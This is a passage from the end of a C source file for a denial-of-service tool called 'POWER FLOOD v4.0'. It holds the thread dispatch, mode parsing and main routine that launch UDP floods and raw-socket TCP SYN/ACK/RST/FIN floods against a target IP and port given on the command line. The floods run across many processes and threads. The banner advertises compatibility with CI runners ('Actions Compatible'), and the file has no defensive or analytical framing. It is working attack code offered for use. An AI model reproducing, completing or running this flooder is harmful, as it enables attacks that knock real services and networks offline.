    for (int s = 0; s < TCP_RAW_SOCKETS; s++) close(raw_socks[s]);
    free(packets);
    free(msgs);
    free(iovs);
    free(addrs);
}

/* ==================== THREAD ENTRY ==================== */
void* flood_thread(void *arg) {
    thread_arg_t *thread = (thread_arg_t *)arg;
    config_t *cfg = thread->cfg;

    bind_core(thread->thread_id);
    seed_rng(thread->thread_id + thread->process_id * 10000);
    build_shuffle_table();

    if (thread->use_tcp) {
        /* TCP flood path */
        flood_tcp(cfg, thread->thread_id);
    } else {
        /* UDP flood path */
        if (cfg->use_gso) {
            flood_gso(cfg, thread->thread_id);
        } else {
            flood_sendmmsg(cfg, thread->thread_id);
        }
    }

    return NULL;
}

/* ==================== RUN FLOOD ==================== */
void run_flood(config_t *cfg, int process_id) {
    pthread_t tid[MAX_THREADS];
    thread_arg_t args[MAX_THREADS];

    int total_threads = cfg->threads;
    int tcp_threads = 0;
    int udp_threads = total_threads;

    if (cfg->attack_mode == MODE_TCP) {
        tcp_threads = total_threads;
        udp_threads = 0;
    } else if (cfg->attack_mode == MODE_BOTH) {
        tcp_threads = total_threads / 2;
        udp_threads = total_threads - tcp_threads;
        if (tcp_threads < 1) tcp_threads = 1;
        if (udp_threads < 1) udp_threads = 1;
    }

    for (int i = 0; i < total_threads; i++) {
        args[i].cfg = cfg;
        args[i].thread_id = i;
        args[i].process_id = process_id;
        /* First udp_threads are UDP, rest are TCP */
        args[i].use_tcp = (i >= udp_threads) ? 1 : 0;
        pthread_create(&tid[i], NULL, flood_thread, &args[i]);
    }

    for (int i = 0; i < total_threads; i++) {
        pthread_join(tid[i], NULL);
    }
}

/* ==================== GSO AVAILABILITY CHECK ==================== */
static int check_gso_support(void) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;

    uint16_t val = 1472;
    int ret = setsockopt(sock, SOL_UDP, UDP_SEGMENT, &val, sizeof(val));
    close(sock);
    return (ret == 0);
}

/* ==================== PARSE MODE ==================== */
static int parse_mode(const char *str) {
    if (!str) return MODE_BOTH;
    if (strcasecmp(str, "udp") == 0) return MODE_UDP;
    if (strcasecmp(str, "tcp") == 0) return MODE_TCP;
    if (strcasecmp(str, "both") == 0) return MODE_BOTH;
    return MODE_BOTH; /* default */
}

static const char* mode_str(int mode) {
    switch (mode) {
        case MODE_UDP:  return "UDP only";
        case MODE_TCP:  return "TCP only";
        case MODE_BOTH: return "UDP + TCP";
        default:        return "Unknown";
    }
}

/* ==================== MAIN ==================== */
int main(int argc, char *argv[]) {
    signal(SIGPIPE, SIG_IGN); /* Ignore broken pipe for TCP */

    if (argc < 4) {
        printf("╔══════════════════════════════════════════════════╗\n");
        printf("║    POWER FLOOD v4.0 — UDP + TCP RAW ENGINE      ║\n");
        printf("╠══════════════════════════════════════════════════╣\n");
        printf("║ No IP Spoofing Required — Actions Compatible    ║\n");
        printf("╚══════════════════════════════════════════════════╝\n\n");
        printf("Usage: %s <ip> <port> <duration> [mode] [pkt_size] [burst] [threads] [processes]\n\n", argv[0]);
        printf("Modes:\n");
        printf("  udp   — UDP flood only (GSO/sendmmsg)\n");
        printf("  tcp   — TCP raw socket SYN/ACK/RST/PSH/FIN flood\n");
        printf("  both  — UDP + TCP combined (default)\n\n");
        printf("Features:\n");
        printf("  UDP: GSO (~44 pkts/syscall), sendmmsg batch, 30+ protocols\n");
        printf("  TCP: Raw socket + IP_HDRINCL, bypasses kernel TCP stack\n");
        printf("  TCP: sendmmsg %d pkts/syscall, 10 flag combos, real src IP\n", TCP_RAW_BATCH);
        printf("  All: %dMB send buffers, multi-process × multi-thread\n", SNDBUF_SIZE / 1024 / 1024);
        return 1;
    }

    config_t cfg;
    memset(&cfg, 0, sizeof(cfg));
    strncpy(cfg.ip_target, argv[1], sizeof(cfg.ip_target) - 1);
    cfg.port = atoi(argv[2]);
    cfg.duration = atoi(argv[3]);
    cfg.attack_mode = (argc >= 5) ? parse_mode(argv[4]) : MODE_BOTH;
    cfg.packet_size = (argc >= 6) ? atoi(argv[5]) : MAX_PACKET_SIZE;
    cfg.burst_size = (argc >= 7) ? atoi(argv[6]) : MAX_BURST;

    int nproc = sysconf(_SC_NPROCESSORS_ONLN);

    cfg.threads = (argc >= 8) ? atoi(argv[7]) : nproc;
    if (cfg.threads > MAX_THREADS) cfg.threads = MAX_THREADS;
    if (cfg.threads < 1) cfg.threads = 1;

    cfg.num_processes = (argc >= 9) ? atoi(argv[8]) : nproc;
    if (cfg.num_processes > 256) cfg.num_processes = 256;
    if (cfg.num_processes < 1) cfg.num_processes = 1;

    /* Auto-detect GSO support (only relevant for UDP mode) */
    cfg.use_gso = (cfg.attack_mode != MODE_TCP) ? check_gso_support() : 0;

    /* Compute stats */
    int tcp_threads = 0, udp_threads = cfg.threads;
    if (cfg.attack_mode == MODE_TCP) {
        tcp_threads = cfg.threads; udp_threads = 0;
    } else if (cfg.attack_mode == MODE_BOTH) {
        tcp_threads = cfg.threads / 2;
        udp_threads = cfg.threads - tcp_threads;
    }

    int total_udp_sockets = cfg.num_processes * udp_threads * SOCKETS_PER_THREAD;
    int total_tcp_raw = cfg.num_processes * tcp_threads * TCP_RAW_SOCKETS;
    int pkts_per_syscall = cfg.use_gso ? (GSO_BATCH_SIZE / cfg.packet_size) : cfg.burst_size;

    printf("╔══════════════════════════════════════════════════╗\n");
    printf("║     POWER FLOOD v4.0 — UDP + TCP RAW ENGINE     ║\n");
    printf("╠══════════════════════════════════════════════════╣\n");
    printf("║ Target     : %-35s║\n", cfg.ip_target);
    printf("║ Port       : %-35d║\n", cfg.port);
    printf("║ Duration   : %-33ds ║\n", cfg.duration);
    printf("║ Mode       : %-35s║\n", mode_str(cfg.attack_mode));
    printf("║ Processes  : %-35d║\n", cfg.num_processes);
    printf("║ Threads    : %-25d(total) ║\n", cfg.threads);
    if (cfg.attack_mode == MODE_BOTH) {
        printf("║   UDP Thds : %-35d║\n", udp_threads);
        printf("║   TCP Thds : %-35d║\n", tcp_threads);
    }
    if (cfg.attack_mode != MODE_TCP) {
        printf("║ Pkt Size   : %-33dB ║\n", cfg.packet_size);
        printf("║ UDP Sockets: %-35d║\n", total_udp_sockets);
        printf("║ GSO Mode   : %-35s║\n", cfg.use_gso ? "ON (~44 pkts/syscall)" : "OFF (sendmmsg fallback)");
        printf("║ Pkts/call  : ~%-34d║\n", pkts_per_syscall);
        printf("║ Burst      : %-35d║\n", cfg.burst_size);
    }
    if (cfg.attack_mode != MODE_UDP) {
        printf("║ TCP Engine : %-35s║\n", "RAW SOCKET (IP_HDRINCL)");
        printf("║ TCP Sockets: %-35d║\n", total_tcp_raw);
        printf("║ TCP Batch  : %d pkts/sendmmsg                   ║\n", TCP_RAW_BATCH);
        printf("║ TCP Flags  : SYN/ACK/PSH/RST/FIN (10 combos)   ║\n");
    }
    printf("║ Sndbuf     : %-33dMB ║\n", SNDBUF_SIZE / 1024 / 1024);
    printf("╚══════════════════════════════════════════════════╝\n");

    printf("[*] Generating payloads...\n");
    generate_payloads();
    printf("[*] Loaded %d UDP payloads (30+ protocols + random)\n", total_payloads);

    if (cfg.attack_mode != MODE_UDP) {
        generate_tcp_payloads(cfg.ip_target);
        printf("[*] Loaded %d TCP payloads (HTTP + random data)\n", tcp_total_payloads);
    }

    printf("[+] LAUNCHING FLOOD — %s mode\n", mode_str(cfg.attack_mode));
    printf("[+] %d processes × %d threads = %d workers\n",
           cfg.num_processes, cfg.threads, cfg.num_processes * cfg.threads);

    for (int i = 0; i < cfg.num_processes; i++) {
        pid_t pid = fork();
        if (pid == 0) {
            run_flood(&cfg, i);
            exit(0);
        }
    }

    for (int i = 0; i < cfg.num_processes; i++) wait(NULL);

    printf("[+] Flood complete.\n");
    return 0;
}
